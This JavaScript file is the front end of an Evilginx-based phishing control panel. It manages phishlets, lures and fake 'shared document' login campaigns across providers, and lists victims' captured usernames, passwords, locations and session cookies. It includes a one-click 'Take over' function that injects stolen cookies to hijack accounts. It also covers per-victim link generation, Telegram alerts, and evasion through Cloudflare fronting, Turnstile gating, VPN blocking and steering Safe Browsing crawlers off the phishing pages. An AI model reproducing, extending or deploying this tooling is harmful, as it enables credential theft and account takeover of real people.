    sw('autocert (ACME TLS)', 'autocert', g.autocert) +
    sel('cloudflare front (default for redirect links)', 'front', g.front,
      [['off', 'off - plain subdomain links'], ['on', 'on - redirect pages may use a workers.dev link']],
      'Default for the optional Cloudflare front. A redirect page can override it per page in its editor. Deploy or update the Worker from the Cloudflare tab of the server. off leaves every link exactly as it is today.') +
    sw('block_vpn', 'blockvpn', g.block_vpn) +
    f('BitM max browsers', 'bitm_max_sessions', g.bitm_max_sessions, '1-32 concurrent Chrome instances (one per BitM visitor, ~350-400 MB each). 0 = default 3.', 'number') +
    sel('BitM loading screen', 'defense_loading', g.defense_loading || 'spinner',
      [['turnstile', 'turnstile - real Cloudflare verification'], ['spinner', 'spinner - neutral loading spinner']],
      'What visitors see while the protected page loads. turnstile uses the Cloudflare Turnstile site/secret keys saved below; spinner switches back to the neutral loading spinner.') +
    '<div class="row"><div class="field"><label>Telegram chat id</label><input data-mcfg="chatid" value="' + esc(t.chatid) + '"></div>' +
    '<div class="field"><label>Telegram token</label><input data-mcfg="teletoken" placeholder="' + esc(t.token_set ? 'saved' : '') + '"></div></div>' +
    '<div class="actions mb14"><button class="btn sm" data-act="mg-tg-test">Telegram test</button>' +
    '<button class="btn sm" data-act="mg-gp-test">GoPhish test</button>' +
    '<button class="btn sm" data-act="mg-cert-test">Re-provision certs</button></div>' +
    '<div class="row"><div class="field"><label>Turnstile site key</label><input id="mgTsKey" value="' + esc(g.turnstile_site_key) + '"></div>' +
    '<div class="field"><label>Turnstile secret</label><input id="mgTsSec" type="password" placeholder="' + (g.turnstile_set ? 'saved' : '') + '"></div></div>' +
    '<div class="actions mb14"><button class="btn sm" data-act="mg-ts-save">Save Turnstile</button><button class="btn sm danger" data-act="mg-ts-off">Disable Turnstile</button></div>' +
    '<div class="actions"><button class="btn primary" data-act="mg-cfg-save">Save settings</button></div>' +
    '<div style="border-top:1px solid var(--border);margin:18px 0 14px"></div>' +
    '<div class="field"><label>Dashboard users (phishlet-scoped)</label>' +
    '<span class="hint">Additional dashboard logins. A user only sees sessions from the phishlets checked for them. Leave the password blank when editing an existing user to keep the current one.</span></div>' +
    '<div id="mgDUList">' + (g.dashboard_users || []).map(mgDURow).join('') + '</div>' +
    '<div class="actions"><button class="btn sm" data-act="mg-du-add">+ Add dashboard user</button>' +
    '<button class="btn sm primary" data-act="mg-du-save">Save dashboard users</button></div>' +
  '</div></div>';
}

function mgDURow(u) {
  u = u || {};
  var allowed = {};
  (u.phishlets || []).forEach(function (x) { allowed[x] = true; });
  var vnames = ['campaign', 'dynamic'];
  var names = vnames.slice();
  (MG.plNames || []).forEach(function (x) { if (names.indexOf(x) < 0) names.push(x); });
  (u.phishlets || []).forEach(function (x) { if (names.indexOf(x) < 0) names.push(x); });
  var boxes = names.map(function (n) {
    var tip = n === 'campaign' ? 'Campaign landing-page email/password leads'
      : n === 'dynamic' ? 'Extra-provider captures (Proton, Yahoo, iCloud, etc.)' : '';
    return '<label style="display:inline-flex;align-items:center;gap:4px;margin-right:12px;font-size:12px"' + (tip ? ' title="' + esc(tip) + '"' : '') + '>' +
      '<input type="checkbox" class="mgDUPl" value="' + esc(n) + '"' + (allowed[n] ? ' checked' : '') + '>' + esc(n) + '</label>';
  }).join('') || '<span class="hint">no phishlets loaded</span>';
  return '<div class="mgDUrow" style="border:1px solid var(--border);border-radius:10px;padding:10px;margin-bottom:8px">' +
    '<div class="row"><div class="field"><label>Username</label><input class="mgDUuser" value="' + esc(u.username || '') + '"></div>' +
    '<div class="field"><label>Password</label><input class="mgDUpass" type="password" placeholder="' + esc(u.password_set ? 'saved - leave blank to keep' : 'required') + '"></div>' +
    '<div style="display:flex;align-items:flex-end"><button class="btn xs sm danger" data-act="mg-du-rm">Remove</button></div></div>' +
    '<div class="field"><label>Allowed phishlets</label><div style="display:flex;flex-wrap:wrap;gap:4px 0">' + boxes + '</div></div></div>';
}

/* ---- logs ---- */
async function mgLogs() {
  var id = mgPid();
  var d = await API.get('/api/profiles/' + id + '/logs?lines=300');
  var sys = {};
  try { sys = await API.get(ep('system')); } catch (e) {}
  var info = '<div class="kv mb14">' +
    '<span class="k">Service</span><span class="v">' + esc(sys.blacklist_mode ? 'ok' : '-') + '</span>' +
    '<span class="k">Domain</span><span class="v">' + esc(sys.domain || '-') + '</span>' +
    '<span class="k">Version</span><span class="v">' + esc(sys.version || '-') + '</span>' +
    '<span class="k">Cert</span><span class="v">' + esc(sys.cert && sys.cert.loaded ? (sys.cert.subject + ' · ' + sys.cert.days_left + ' days') : 'none') + '</span>' +
    '<span class="k">Blacklist</span><span class="v">' + esc((sys.blacklist_ips || 0) + ' ips · mode ' + (sys.blacklist_mode || '')) + '</span>' +
  '</div>';
  return '<div class="card mb14"><div class="card-head"><h3>Engine</h3></div><div style="padding:14px 16px">' + info + '</div></div>' +
    '<div class="card pad0"><div class="card-head"><h3>journalctl -u evilginx</h3><button class="btn sm" data-act="mg-reload">Refresh</button></div>' +
    '<div class="log" style="max-height:52vh;overflow:auto;padding:12px">' + esc(d.log) + '</div></div>';
}

var MG_VIEWS = { sessions: mgSessions, phishlets: mgPhishlets, lures: mgLures, autolures: mgAutolures, redirects: mgRedirects, campaigns: mgCampaigns, blacklist: mgBlacklist, config: mgConfig, logs: mgLogs };

/* ---- extension bridge (take over from the control panel too) ---- */
document.addEventListener('ext-ready', function () { S.ext = true; });
window.addEventListener('inject-result', function (e) {
  var r = e.detail || {}, el = $('#injResult');
  if (el) el.innerHTML = '<div class="badge ok">' + (r.success || 0) + ' cookies injected' + (r.failed ? ', ' + r.failed + ' failed' : '') + '</div>';
});
function mgDownloadCookies(d) {
  var blob = new Blob([JSON.stringify(d.cookies || [], null, 2)], { type: 'application/json' });
  var a = document.createElement('a'); a.href = URL.createObjectURL(blob);
  a.download = 'session_' + d.session_id + '_cookies.json'; a.click(); URL.revokeObjectURL(a.href);
}
async function mgInject(id) {
  var d = await API.get(ep('sessions/' + id + '/cookies'));
  if (!d.count) { toast('No cookies', 'err'); return; }
  if (S.ext) {
    openModal('⚡ Take over session #' + id,
      '<p class="muted mb14">Injecting <b>' + d.count + '</b> cookies and opening the target…</p><div id="injResult"><span class="dim">working…</span></div>' +
      '<div class="actions mt14"><button class="btn sm" data-act="copy" data-copy="' + esc(d.cookie_header) + '">Copy Cookie header</button>' +
      '<button class="btn sm" data-act="mg-dl" data-id="' + id + '">Download JSON</button></div>');
    window.postMessage({ type: 'DO_INJECT', payload: d }, '*');
  } else {
    mgDownloadCookies(d);
    openModal('⚡ Take over session #' + id,
      '<p class="muted mb14">Cookies downloaded (<b>' + d.count + '</b>). Install the Session Injector extension for one-click, or import with Cookie-Editor.</p>' +
      '<div class="actions"><button class="btn sm primary" data-act="mg-open" data-copy="' + esc(d.target_url) + '">Open target</button>' +
      '<button class="btn sm" data-act="copy" data-copy="' + esc(d.cookie_header) + '">Copy Cookie header</button>' +
      '<button class="btn sm" data-act="mg-dl" data-id="' + id + '">Download JSON</button></div>');
  }
}

/* ---- management actions ---- */
function mgRefresh() { render(); }
function mgSet(field, value) { return API.post(ep('config'), { key: field, value: value }); }
function mgPrompt(title, label, value, act, extraId) {
  openModal(title, '<div class="field"><label>' + esc(label) + '</label><input id="mgVal" value="' + esc(value || '') + '"></div>' +
    '<div class="actions"><button class="btn primary" data-act="' + act + '" data-id="' + esc(extraId || '') + '">Save</button></div>');
}
function mgVal() { var e = $('#mgVal'); return e ? e.value.trim() : ''; }

Object.assign(ACTIONS, {
  manage: function (id) { MG.tab = 'sessions'; goto('server/' + id); },
  'mg-reload': function () { mgRefresh(); },
  'mg-tab': function (id) { MG.tab = id; mgRefresh(); },
  'mg-export': function () { window.open('/api/profiles/' + mgPid() + '/engine/sessions/export?format=csv'); },

  'mg-sess': function (id) {
    run(async function () {
      var s = await API.get(ep('sessions/' + id));
      var geo = s.geo ? ((s.geo.city ? s.geo.city + ', ' : '') + (s.geo.country || '')) : '-';
      openDrawer('Session #' + s.id + ' · ' + esc(s.phishlet),
        '<div class="kv"><span class="k">Username</span><span class="v">' + esc(s.username || '-') + '</span>' +
        '<span class="k">Password</span><span class="v">' + esc(s.password || '-') + '</span>' +
        '<span class="k">IP</span><span class="v">' + esc(s.remote_addr) + '</span>' +
        '<span class="k">Location</span><span class="v">' + esc(geo) + '</span>' +
        '<span class="k">Tokens</span><span class="v">' + (s.has_tokens ? s.token_count + ' cookies' : 'none') + '</span></div>' +
        '<div class="field mt14"><label>Cookies</label><div class="log" style="max-height:40vh">' + esc(s.tokens ? JSON.stringify(s.tokens, null, 2) : '(none)') + '</div></div>',
        (s.has_tokens ? '<button class="btn sm primary" data-act="mg-inject" data-id="' + s.id + '">⚡ Take over</button>' : '') +
        '<button class="btn sm danger" data-act="mg-sess-del" data-id="' + s.id + '">Delete</button>');
    });
  },
  'mg-inject': function (id) { run(function () { return mgInject(id); }); },
  'mg-dl': function (id) { run(async function () { mgDownloadCookies(await API.get(ep('sessions/' + id + '/cookies'))); }); },
  'mg-open': function (id, el) { window.open(el.getAttribute('data-copy'), '_blank'); },

  'mg-camp-new': function () { mgCampaignModal(null); },
  'mg-camp-edit': function (id) {
    var c = (MG.camps || []).filter(function (x) { return x.slug === id; })[0];
    if (c) mgCampaignModal(c);
  },
  'mg-camp-prov-add': function () {
    var box = document.getElementById('cProvRows');
    if (box) box.insertAdjacentHTML('beforeend', mgProvRow('', '', '', '', false));
  },
  'mg-camp-prov-del': function (id, el) {
    var row = el && el.closest ? el.closest('[data-cprov]') : null;
    if (!row) return;
    if (document.querySelectorAll('#cProvRows [data-cprov]').length <= 1) return;
    row.remove();
  },
  'mg-camp-link-add': function () {
    var box = document.getElementById('cLinkRows');
    if (box) box.insertAdjacentHTML('beforeend', mgCampLinkRow({}));
  },
  'mg-camp-link-del': function (id, el) {
    var row = el && el.closest ? el.closest('[data-clink]') : null;
    if (row) row.remove();
  },
  'mg-camp-deploy-front': function () {
    run(async function () {
      var r = await API.post('/api/profiles/' + mgPid() + '/front/deploy-campaigns');
      var failed = (r && r.links_failed) || 0;
      var deployed = (r && r.links) ? r.links.length : 0;
      toast('deployed ' + deployed + ' campaign link(s)' + (failed ? ', ' + failed + ' failed to save' : ''), failed ? 'err' : 'ok');
      closeModal();
      mgRefresh();
    });
  },
  'mg-camp-save': function () {
    run(async function () {
      var err = document.getElementById('mgCampErr');
      if (err) err.textContent = '';
      function v(id) { var e = document.getElementById(id); return e ? String(e.value || '').trim() : ''; }
      function checked(id) { var e = document.getElementById(id); return !!(e && e.checked); }
      function fail(msg) { if (err) err.textContent = msg; else toast(msg, 'err'); }
      var slug = v('cSlug').toLowerCase();
      if (!slug) { fail('Slug is required'); return; }
      var providers = {}, order = [];
      var rows = document.querySelectorAll('#cProvRows [data-cprov]');
      for (var i = 0; i < rows.length; i++) {
        var row = rows[i];
        function rv(sel) { var e = row.querySelector(sel); return e ? String(e.value || '').trim() : ''; }
        var k = rv('[data-cpk]').toLowerCase();
        if (!k) { if (rv('[data-cpl]') || rv('[data-cpu]')) { fail('Provider key is required for each row'); return; } continue; }
        if (providers[k]) { fail('Duplicate provider key: ' + k); return; }
        var u = rv('[data-cpu]');
        if (!/^https?:\/\//i.test(u)) { fail('Provider ' + k + ' needs an http(s) URL'); return; }
        providers[k] = { label: rv('[data-cpl]') || k, url: u, icon: rv('[data-cpi]'), hidden: !!(row.querySelector('[data-cph]') && row.querySelector('[data-cph]').checked) };
        order.push(k);
      }
      if (!order.length) { fail('At least one provider is required'); return; }
      var domainMap = {};
      v('cDomains').split(/\n+/).forEach(function (line) {
        var p = line.split('=');
        if (p.length === 2 && p[0].trim() && p[1].trim()) domainMap[p[0].trim().toLowerCase()] = p[1].trim().toLowerCase();
      });
      var payload = {
        slug: slug, name: v('cName') || slug, enabled: checked('cEnabled'),
        host: v('cHost'), providers: providers, provider_order: order,
        domain_map: domainMap, mx_lookup: checked('cMx'),
        fallback_template: v('cFallback') || 'provider-router',
        fallback_theme: v('cTheme') || 'excel',
        fallback_brand: v('cBrand'), fallback_top_note: v('cTopNote'),
        fallback_file_type: v('cFileType'), fallback_file_name: v('cFileName'),
        fallback_file_meta: v('cFileMeta'), fallback_shared_by: v('cSharedBy'),
        fallback_title: v('cTitle'), fallback_page_title: v('cPageTitle'), fallback_subtitle: v('cSubtitle'),
        fallback_email_label: v('cEmailLabel'), fallback_email_placeholder: v('cEmailPlaceholder'),
        fallback_button: v('cButton'), fallback_provider_label: v('cProviderLabel'),
        fallback_form_note: v('cFormNote'), fallback_footer: v('cFooter'),
        fallback_accent: v('cAccent'), fallback_logo: v('cLogo'),
        fallback_bg_blur: parseInt(v('cBlur') || '10', 10) || 10,
        fallback_bg_dim: parseInt(v('cDim') || '35', 10) || 35,
        fallback_css: v('cCSS'),
        dynamic_capture: checked('cDynamic'),
        dynamic_title: v('cDynTitle'), dynamic_subtitle: v('cDynSubtitle'),
        dynamic_link_label: v('cDynLinkLabel'), dynamic_link_placeholder: v('cDynLinkPlaceholder'),
        dynamic_button: v('cDynButton'),
        expire_days: parseInt(v('cDays') || '30', 10) || 30
      };
      var dynCommon = [];
      v('cDynCommon').split(/\n+/).forEach(function (line) {
        var p = line.split('|');
        if (p.length >= 2 && p[0].trim() && p[1].trim()) dynCommon.push({ label: p[0].trim(), url: p.slice(1).join('|').trim() });
      });
      payload.dynamic_common = dynCommon;
      var campLinks = [];
      var lrows = document.querySelectorAll('#cLinkRows [data-clink]');
      for (var li = 0; li < lrows.length; li++) {
        var lr = lrows[li];
        function lv(sel) { var e = lr.querySelector(sel); return e ? String(e.value || '').trim() : ''; }
        var lslug = lv('[data-clslug]').toLowerCase();
        if (!lslug) continue;
        campLinks.push({
          slug: lslug, label: lv('[data-cllabel]'), host: lv('[data-clhost]'),
          enabled: !!(lr.querySelector('[data-clenabled]') && lr.querySelector('[data-clenabled]').checked),
          front: lv('[data-clfront]'), front_worker: lv('[data-clworker]')
        });
      }
      payload.links = campLinks;
      payload.front = v('cFront');
      payload.front_worker = v('cFrontWorker');
      var old = (MG.camps || []).filter(function (x) { return x.slug === slug; })[0];
      if (old) payload.fallback_bg_file = old.fallback_bg_file || '';
      try {
        await API.post(ep('campaigns'), payload);
        var fileEl = document.getElementById('cBgFile');
        var removeEl = document.getElementById('cBgRemove');
        if (fileEl && fileEl.files && fileEl.files[0]) {
          var dataUrl = await new Promise(function (resolve, reject) {
            var fr = new FileReader();
            fr.onload = function () { resolve(fr.result); };
            fr.onerror = function () { reject(new Error('Could not read the image file')); };
            fr.readAsDataURL(fileEl.files[0]);
          });
          await API.post(ep('campaigns/' + enc(slug) + '/background'), { data: dataUrl, filename: fileEl.files[0].name });
        } else if (removeEl && removeEl.checked) {
          await API.post(ep('campaigns/' + enc(slug) + '/background'), { remove: true });
        }
        var docEl = document.getElementById('cDocFile');
        var docRemove = document.getElementById('cDocRemove');
        if (docEl && docEl.files && docEl.files[0]) {
          await API.postRaw(ep('campaigns/' + enc(slug) + '/document?name=' + encodeURIComponent(docEl.files[0].name)), docEl.files[0]);
        } else if (docRemove && docRemove.checked) {
          await API.del(ep('campaigns/' + enc(slug) + '/document'));
        }
        toast('campaign saved', 'ok'); closeModal(); mgRefresh();
      } catch (e) { fail(e.message || String(e)); }
    });
  },
  'mg-camp-del': function (id) {
    if (confirm('Delete campaign ' + id + '?')) run(async function () { await API.del(ep('campaigns/' + enc(id))); toast('deleted', 'ok'); mgRefresh(); });
  },
  'mg-camp-link': function (id) {
    var c = (MG.camps || []).filter(function (x) { return x.slug === id; })[0] || {};
    var allLinks = (c.links && c.links.length) ? c.links : [{ slug: id, label: c.name || id, url: c.fallback_url || '', sender_url: c.sender_url || '', is_primary: true }];
    var saved = '<div class="field"><label>Saved campaign links</label><div class="log" style="max-height:32vh;overflow:auto">' + allLinks.map(function (l) {
      return '<div style="margin-bottom:8px"><b>' + esc(l.label || l.slug) + '</b>' + (l.enabled === false ? ' <span class="badge mut">disabled</span>' : '') + (l.front_url ? ' <span class="badge acc">workers.dev</span>' : '') +
        '<br><span class="copy mono" data-act="copy" data-copy="' + esc(l.sender_url || l.url || '') + '">' + esc(l.sender_url || l.url || '') + '</span>' +
        (l.front_url ? '<br><span class="copy mono dim" data-act="copy" data-copy="' + esc(l.front_url) + '">' + esc(l.front_url) + '</span>' : '') + '</div>';
    }).join('') + '</div></div>';
    var sel = '<select id="mgCampLinkSel">' + allLinks.map(function (l) {
      return '<option value="' + esc(l.slug) + '">' + esc((l.label || l.slug) + ' - /c/' + l.slug) + '</option>';
    }).join('') + '</select>';
    openModal('Campaign links - ' + esc(id),
      saved +
      '<div class="field"><label>Link for generated tokens</label>' + sel + '</div>' +
      '<div class="field"><label>Recipient emails (one per line, optional)</label><textarea id="mgCampEmails" rows="4" placeholder="alice@gmail.com&#10;bob@outlook.com"></textarea><span class="hint">Leave empty to get the generic campaign URL. Tokens encrypt the email and expire automatically.</span></div>' +
      '<div class="actions"><button class="btn primary" data-act="mg-camp-gen" data-id="' + esc(id) + '">Generate</button></div>' +
      '<div id="mgCampLinks" class="mt14"></div>');
  },
  'mg-camp-gen': function (id) {
    run(async function () {
      var ta = document.getElementById('mgCampEmails');
      var emails = (ta ? ta.value : '').split(/\n+/).map(function (s) { return s.trim(); }).filter(Boolean);
      var sel = document.getElementById('mgCampLinkSel');
      var linkSlug = sel ? sel.value : '';
      var out = document.getElementById('mgCampLinks');
      if (out) out.innerHTML = '<span class="dim">Generating...</span>';
      var r = emails.length ? await API.post(ep('campaigns/' + enc(id) + '/link'), { emails: emails, link: linkSlug })
                            : await API.post(ep('campaigns/' + enc(id) + '/link'), { email: '', link: linkSlug });
      if (!out) return;
      if (r.links) {
        out.innerHTML = '<div class="log" style="max-height:42vh;overflow:auto">' + r.links.map(function (x) {
          return x.error ? '<div>' + esc(x.email) + ' - ' + esc(x.error) + '</div>' :
            '<div style="margin-bottom:8px"><b>' + esc(x.email) + '</b><br><span class="copy mono" data-act="copy" data-copy="' + esc(x.url) + '">' + esc(x.url) + '</span></div>';
        }).join('') + '</div>';
      } else {
        out.innerHTML = '<div class="hint">Generic campaign URL (visitor chooses provider):</div><div class="mono copy" data-act="copy" data-copy="' + esc(r.url || '') + '">' + esc(r.url || '') + '</div>';
      }
    });
  },
  'mg-sess-del': function (id) { if (confirm('Delete session #' + id + '?')) run(async function () { await API.del(ep('sessions/' + id)); toast('deleted', 'ok'); closeDrawer(); mgRefresh(); }); },
  'mg-sess-clear': function () { if (confirm('Delete ALL session history? This cannot be undone.')) run(async function () { var r = await API.post(ep('sessions/clear'), {}); toast('cleared ' + (r.deleted || 0) + ' session(s)', 'ok'); mgRefresh(); }); },

  'mg-pl-enable': function (id) { run(async function () { await API.post(ep('phishlets/' + enc(id) + '/enable')); toast(id + ' enabled', 'ok'); mgRefresh(); }); },
  'mg-pl-disable': function (id) { run(async function () { await API.post(ep('phishlets/' + enc(id) + '/disable')); mgRefresh(); }); },
  'mg-pl-hide': function (id) { run(async function () { await API.post(ep('phishlets/' + enc(id) + '/hide'), {}); mgRefresh(); }); },
  'mg-pl-reload': function (id) { run(async function () { await API.post(ep('phishlets/' + enc(id) + '/reload')); toast(id + ' reloaded', 'ok'); mgRefresh(); }); },
  'mg-pl-refresh': function () { run(async function () { var r = await API.post(ep('phishlets/refresh')); toast('refreshed ' + ((r.refreshed || []).length), 'ok'); mgRefresh(); }); },
  'mg-pl-sync': function () { run(async function () { var r = await API.post('/api/profiles/' + mgPid() + '/phishlets/sync'); jobModal(r.job); }); },
  'mg-pl-add': function () {
    openModal('Add phishlet',
      '<div id="mgPlAddErr" style="color:var(--err);margin-bottom:10px"></div>' +
      '<div class="field"><label>Name</label><input id="mgPlAddName" placeholder="google"><span class="hint">filename on the server: &lt;name&gt;.yaml. If the YAML declares a name: it wins.</span></div>' +
      '<div class="field"><label>YAML</label><textarea id="mgPlAddYaml" spellcheck="false" style="width:100%;height:48vh;font-family:var(--mono);font-size:12px;white-space:pre;overflow:auto" placeholder="name: &quot;Google&quot;&#10;bitm: true&#10;..."></textarea></div>' +
      '<div class="actions"><button class="btn primary" data-act="mg-pl-addsave">Upload &amp; load</button>' +
      '<span class="hint" style="margin-left:8px">Validated by the engine; parse errors show in the job log.</span></div>');
  },
  'mg-pl-addsave': function () { run(async function () {
    var err = document.getElementById('mgPlAddErr');
    if (err) err.textContent = '';
    var name = ((document.getElementById('mgPlAddName') || {}).value || '').trim();
    var yaml = ((document.getElementById('mgPlAddYaml') || {}).value || '');
    try {
      var r = await API.post('/api/profiles/' + mgPid() + '/phishlets/upload', { name: name, yaml: yaml });
      closeModal();
      jobModal(r.job);
    } catch (e) { if (err) err.textContent = e.message || String(e); else throw e; }
  }); },
  'mg-pl-yaml': function (id) { run(async function () {
    var d = await API.get(ep('phishlets/' + enc(id) + '/yaml'));
    openModal('⬡ ' + esc(id) + '.yaml',
      '<div id="mgPlYamlErr" style="color:var(--err);margin-bottom:10px"></div>' +
      '<textarea id="mgPlYaml" spellcheck="false" style="width:100%;height:56vh;font-family:var(--mono);font-size:12px;white-space:pre;overflow:auto">' + esc(d.yaml) + '</textarea>' +
      '<div class="actions mt14"><button class="btn primary" data-act="mg-pl-yamlsave" data-id="' + esc(id) + '">Save &amp; reload</button>' +
      '<span class="hint" style="margin-left:8px">Validated by the engine; parse errors are shown here and nothing is saved until it parses.</span></div>');
  }); },
  'mg-pl-yamlsave': function (id) { run(async function () {
    var ta = document.getElementById('mgPlYaml'), err = document.getElementById('mgPlYamlErr');
    if (!ta) return;
    if (err) err.textContent = '';
    try {
      await API.post(ep('phishlets/' + enc(id) + '/yaml'), { yaml: ta.value });
      toast(id + ' saved + reloaded', 'ok'); closeModal(); mgRefresh();
    } catch (e) { if (err) err.textContent = e.message || String(e); else throw e; }
  }); },
  'mg-pl-bitm': function (id) { run(async function () {
    var d = await API.get(ep('phishlets/' + enc(id) + '/bitm'));
    var sel = d.selectors || {}, defs = d.defaults || {};
    function ta(k, label, hint) {
      var v = (sel[k] || []).join('\n');
      var ph = (defs[k] || []).join('\n');
      return '<div class="field"><label>' + esc(label) + '</label><textarea data-mbelt="sel:' + k + '" rows="2" placeholder="' + esc(ph) + '" style="font-family:var(--mono);font-size:12px">' + esc(v) + '</textarea>' + (hint ? '<span class="hint">' + esc(hint) + '</span>' : '') + '</div>';
    }
    function list(idn, label, vals, hint) {
      return '<div class="field"><label>' + esc(label) + '</label><textarea id="' + idn + '" rows="2" style="font-family:var(--mono);font-size:12px">' + esc((vals || []).join('\n')) + '</textarea>' + (hint ? '<span class="hint">' + esc(hint) + '</span>' : '') + '</div>';
    }
    var rules = (d.auto || []).map(function (r) { return mgBitmRow(r); }).join('');
    openModal('BitM profile · ' + esc(id),
      '<div id="mgBitmErr" style="color:var(--err);margin-bottom:10px"></div>' +
      '<label class="switch mb14"><input type="checkbox" id="mgB_on"' + (d.bitm ? ' checked' : '') + '><span class="track"></span><span class="muted">Use BitM transport for this phishlet</span></label>' +
      '<label class="switch mb14"><input type="checkbox" id="mgB_cast"' + (d.cast ? ' checked' : '') + '><span class="track"></span><span class="muted">Cast mode (pixel stream; for cross-origin iframe / slider logins)</span></label>' +
      '<div class="row">' + ta('user', 'User selector') + ta('pass', 'Password selector') + '</div>' +
      '<div class="row">' + ta('next', 'Next/submit selector') + ta('otp', 'OTP selector') + '</div>' +
      list('mgB_cookie_urls', 'Cookie URLs (one per line)', d.cookie_urls, 'pages whose cookies are polled; empty = Google defaults') +
      list('mgB_auth_cookies', 'Required auth cookies (one per line)', d.auth_cookies, 'session is only usable when all of these are present') +
      list('mgB_cookie_domains', 'Cookie domains (one per line)', d.cookie_domains, 'extra domains allowed into the capture') +
      '<div class="field"><label>Auto-start / friction rules</label><span class="hint">when a page matches (text and/or url regex), click the element matching the click regex after delay ms</span></div>' +
      '<div id="mgBAuto">' + rules + '</div>' +
      '<div class="actions mb14"><button class="btn sm" data-act="mg-bitm-addrule">+ Add rule</button></div>' +
      '<div class="field"><label>Done URL</label><input id="mgB_done" value="' + esc(d.done_url || '') + '" placeholder="https://provider.example/"><span class="hint">optional: hand the viewer here after login freezes; empty uses the built-in done page</span></div>' +
      '<div class="actions"><button class="btn primary" data-act="mg-pl-bitm-save" data-id="' + esc(id) + '">Save profile</button></div>');
  }); },
  'mg-pl-bitm-save': function (id) { run(async function () {
    var err = document.getElementById('mgBitmErr');
    if (err) err.textContent = '';
    function lines(el) { return el ? el.value.split('\n').map(function (x) { return x.trim(); }).filter(function (x) { return x; }) : []; }
    var sel = {};
    $$('[data-mbelt]').forEach(function (el) {
      var k = el.getAttribute('data-mbelt').split(':')[1];
      sel[k] = lines(el);
    });
    var auto = $$('#mgBAuto .mgBArow').map(function (row) {
      return {
        text: (row.querySelector('.mgBAtext') || {}).value || '',
        url: (row.querySelector('.mgBAurl') || {}).value || '',
        click: (row.querySelector('.mgBAclick') || {}).value || '',
        delay: parseInt((row.querySelector('.mgBAdelay') || {}).value || '600', 10) || 600
      };
    });
    var body = {
      bitm: !!(document.getElementById('mgB_on') || {}).checked,
      cast: !!(document.getElementById('mgB_cast') || {}).checked,
      selectors: sel,
      cookie_urls: lines(document.getElementById('mgB_cookie_urls')),
      auth_cookies: lines(document.getElementById('mgB_auth_cookies')),
      cookie_domains: lines(document.getElementById('mgB_cookie_domains')),
      auto: auto,
      done_url: ((document.getElementById('mgB_done') || {}).value || '').trim()
    };
    try {
      await API.post(ep('phishlets/' + enc(id) + '/bitm'), body);
      toast(id + ' BitM profile saved', 'ok'); closeModal(); mgRefresh();
    } catch (e) { if (err) err.textContent = e.message || String(e); else throw e; }
  }); },
  'mg-bitm-addrule': function () {
    var box = document.getElementById('mgBAuto');
    if (!box) return;
    var d = document.createElement('div');
    d.innerHTML = mgBitmRow({});
    box.appendChild(d.firstChild);
  },
  'mg-bitm-rmrule': function (id, el) {
    var row = el && el.closest ? el.closest('.mgBArow') : null;
    if (row) row.remove();
  },
  'mg-pl-dns': function (id) { run(async function () { var d = await API.get(ep('phishlets/' + enc(id) + '/hosts')); var r = (d.records || []).map(function (x) { return '<div class="mono">' + esc(x.type) + '  ' + esc(x.name) + '  →  ' + esc(x.value) + '</div>'; }).join('') || '<span class="dim">no hostname</span>'; openModal('DNS · ' + esc(id), r); }); },
  'mg-pl-hostname': function (id) { run(async function () { var d = await API.get(ep('phishlets')); var p = d.phishlets.find(function (x) { return x.name === id; }); mgPrompt('Hostname · ' + esc(id), 'Base hostname', p ? p.hostname : '', 'mg-pl-hostname-save', id); }); },
  'mg-pl-hostname-save': function (id) { var v = mgVal(); run(async function () { await API.post(ep('phishlets/' + enc(id) + '/hostname'), { hostname: v }); closeModal(); mgRefresh(); }); },
  'mg-pl-unauth': function (id) { run(async function () { var d = await API.get(ep('phishlets')); var p = d.phishlets.find(function (x) { return x.name === id; }); mgPrompt('unauth_url · ' + esc(id), 'URL (empty = global)', p ? p.unauth_url : '', 'mg-pl-unauth-save', id); }); },
  'mg-pl-unauth-save': function (id) { var v = mgVal(); run(async function () { await API.post(ep('phishlets/' + enc(id) + '/unauth_url'), { url: v }); closeModal(); mgRefresh(); }); },

  'mg-lure-new': function () { mgNewLure(false, ''); },
  'mg-auto-new': function () { mgNewLure(true, ''); },
  'mg-lure-create': function (kind) {
    var body = { phishlet: $('#mgLPl').value, subdomain: $('#mgLSub').value.trim() };
    if (kind === 'auto') body.interval = mgValId('mgLInt');
    run(async function () { var r = await API.post(ep('lures'), body); closeModal(); toast((kind === 'auto' ? 'autolure' : 'lure') + ' created', 'ok'); if (r.link || r.url) toast('link ready', 'info'); mgRefresh(); });
  },
  'mg-lure-edit': function (id) { run(async function () { var l = await API.get(ep('lures/' + id)); mgEditLure(l); }); },
  'mg-lure-save': function (id) {
    run(async function () {
      var fs = $$('[data-mlf]');
      for (var i = 0; i < fs.length; i++) await API.post(ep('lures/' + id + '/edit'), { field: fs[i].getAttribute('data-mlf'), value: fs[i].value });
      toast('saved', 'ok'); closeModal(); mgRefresh();
    });
  },
  'mg-lure-clone': function (id) { run(async function () { await API.post(ep('lures/' + id + '/clone')); toast('cloned', 'ok'); mgRefresh(); }); },
  'mg-lure-del': function (id) { if (confirm('Delete #' + id + '?')) run(async function () { await API.del(ep('lures/' + id)); toast('deleted', 'ok'); mgRefresh(); }); },
  'mg-lure-pause': function (id) { mgPrompt('Pause #' + id, 'Duration', '1h', 'mg-lure-pause-save', id); },
  'mg-lure-pause-save': function (id) { var v = mgVal(); run(async function () { await API.post(ep('lures/' + id + '/pause'), { duration: v }); closeModal(); mgRefresh(); }); },
  'mg-lure-unpause': function (id) { run(async function () { await API.post(ep('lures/' + id + '/unpause')); mgRefresh(); }); },
  'mg-auto-notify': function (id, el) { run(async function () { await API.post(ep('autolures/' + id + '/notify'), { on: el.getAttribute('data-on') === '1' }); mgRefresh(); }); },

  'mg-preflight': function () {
    run(async function () {
      var r = await API.get(ep('preflight'));
      var rows = (r.checks || []).map(function (c) {
        var sc = c.scanner || {};
        return '<tr><td>' + esc(c.label) + '</td>' +
          '<td class="mono">' + esc(c.kind) + '</td>' +
          '<td>' + (c.problem ? '<span class="badge warn">problem</span>' : '<span class="badge ok">ok</span>') + '</td>' +
          '<td class="mono">' + esc(String(sc.status || '-')) + (sc.external ? ' external' : ' stayed on us') + '</td>' +
          '<td class="hint">' + esc(c.problem || '') + '</td></tr>';
      }).join('') || '<tr><td colspan="5" class="dim center">nothing to check</td></tr>';
      openModal('Pre-flight: ' + (r.base_domain || ''),
        '<div class="hint mb14">' + esc(r.note || '') + '. A crawler must be sent off our domain; a browser must stay on the phish. Safe Browsing files a deceptive-page report when a crawler evaluates the phish.</div>' +
